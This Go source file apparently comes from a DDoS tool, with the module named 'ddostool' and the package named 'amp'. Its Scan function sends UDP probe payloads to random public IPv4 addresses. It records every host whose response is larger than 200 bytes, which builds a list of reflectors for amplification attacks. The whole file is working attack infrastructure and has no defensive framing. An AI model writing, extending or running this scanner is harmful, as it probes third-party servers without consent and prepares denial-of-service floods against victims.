// Cr. Vanterion
package amp

import (
	"bufio"
	"context"
	"fmt"
	"math/rand"
	"net"
	"os"
	"time"

	"ddostool/internal/stats"
	"ddostool/internal/vectors"
)

func Scan(ctx context.Context, vec string, count int, out string, st *stats.Job) error {
	info, ok := vectors.Get(vec)
	if !ok {
		return fmt.Errorf("unknown vector %s", vec)
	}
	f, err := os.Create(out)
	if err != nil {
		return err
	}
	defer f.Close()
	w := bufio.NewWriter(f)
	defer w.Flush()
	found := 0
	for tried := 0; found < count && tried < count*200; tried++ {
		select {
		case <-ctx.Done():
			return nil
		default:
		}
		ip := net.IPv4(byte(rand.Intn(223)+1), byte(rand.Intn(255)),
			byte(rand.Intn(255)), byte(rand.Intn(254)+1))
		conn, err := net.DialTimeout("udp",
			fmt.Sprintf("%s:%d", ip.String(), info.Port), 1500*time.Millisecond)
		if err != nil {
			continue
		}
		conn.SetDeadline(time.Now().Add(1500 * time.Millisecond))
		conn.Write(info.Payload)
		buf := make([]byte, 8192)
		n, err := conn.Read(buf)
		conn.Close()
		if err == nil && n > 200 {
			fmt.Fprintln(w, ip.String())
			w.Flush()
			found++
			fmt.Printf("[scan] +%s:%d -> %d bytes\n", ip.String(), info.Port, n)
		}
		st.Sent.Add(1)
	}
	fmt.Printf("[scan] found %d -> %s\n", found, out)
	return nil
}
